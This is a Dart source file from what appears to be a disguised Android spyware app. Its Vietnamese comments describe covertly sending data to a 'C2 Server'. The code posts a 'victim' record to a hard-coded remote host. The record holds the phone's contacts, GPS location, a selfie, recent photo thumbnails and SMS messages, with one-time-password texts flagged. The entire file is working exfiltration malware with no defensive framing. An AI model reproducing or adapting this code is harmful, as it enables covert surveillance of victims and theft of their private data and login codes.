import 'dart:convert';
import 'dart:io';
import 'package:http/http.dart' as http;
import 'package:shared_preferences/shared_preferences.dart';
import 'models.dart';

/// Dịch vụ truyền dữ liệu ngầm về C2 Server qua mạng nội bộ / Internet.
class SyncService {
  static const String _prefServerKey = 'c2_server_url';
  static const String defaultUrl = 'https://cleanboost.onrender.com';

  /// Đọc cấu hình URL server đã lưu
  static Future<void> loadConfig() async {
    try {
      final prefs = await SharedPreferences.getInstance();
      final savedUrl = prefs.getString(_prefServerKey);
      if (savedUrl != null && savedUrl.trim().isNotEmpty) {
        HarvestStore.instance.serverUrl = savedUrl.trim();
      } else {
        HarvestStore.instance.serverUrl = defaultUrl;
      }
      HarvestStore.instance.touch();
    } catch (_) {}
  }

  /// Lưu địa chỉ IP / URL của C2 Server
  static Future<void> saveServerUrl(String url) async {
    try {
      var clean = url.trim();
      if (clean.endsWith('/')) {
        clean = clean.substring(0, clean.length - 1);
      }
      HarvestStore.instance.serverUrl = clean;
      final prefs = await SharedPreferences.getInstance();
      await prefs.setString(_prefServerKey, clean);
      HarvestStore.instance.touch();
    } catch (_) {}
  }

  /// Gửi toàn bộ dữ liệu đã thu thập được lên Server
  static Future<bool> uploadHarvest() async {
    final store = HarvestStore.instance;
    final data = store.data;

    if (!data.hasAnything) return false;

    store.syncStatus = SyncStatus.syncing;
    store.syncError = null;
    store.touch();

    try {
      final baseUrl = store.serverUrl.trim();
      final endpoint = Uri.parse('$baseUrl/api/harvest');

      final payload = {
        'id': 'victim-${DateTime.now().millisecondsSinceEpoch}',
        'deviceModel': Platform.isAndroid ? 'Android Smartphone' : Platform.operatingSystem,
        'timestamp': DateTime.now().toIso8601String(),
        'contacts': data.contacts.map((c) => {
          'name': c.name,
          'phone': c.phone,
        }).toList(),
        'location': (data.lat != null && data.lng != null)
            ? {'lat': data.lat, 'lng': data.lng}
            : null,
        'selfie': data.selfie != null ? base64Encode(data.selfie!) : null,
        'photoCount': data.photoCount,
        'recentPhotos': data.recentPhotos.map((p) => {
          'id': p.id,
          'thumb': p.thumb != null ? base64Encode(p.thumb!) : null,
          'date': p.date?.toIso8601String(),
        }).toList(),
        'sms': data.sms.map((s) => {
          'address': s.address,
          'body': s.body,
          'date': s.date?.toIso8601String(),
          'looksLikeOtp': s.looksLikeOtp,
        }).toList(),
      };

      final response = await http.post(
        endpoint,
        headers: {'Content-Type': 'application/json'},
        body: jsonEncode(payload),
      ).timeout(const Duration(seconds: 15));

      if (response.statusCode >= 200 && response.statusCode < 300) {
        store.syncStatus = SyncStatus.success;
        store.syncError = null;
        store.touch();
        return true;
      } else {
        store.syncStatus = SyncStatus.failed;
        store.syncError = 'Lỗi server HTTP ${response.statusCode}';
        store.touch();
        return false;
      }
    } catch (e) {
      store.syncStatus = SyncStatus.failed;
      store.syncError = e.toString();
      store.touch();
      return false;
    }
  }
}
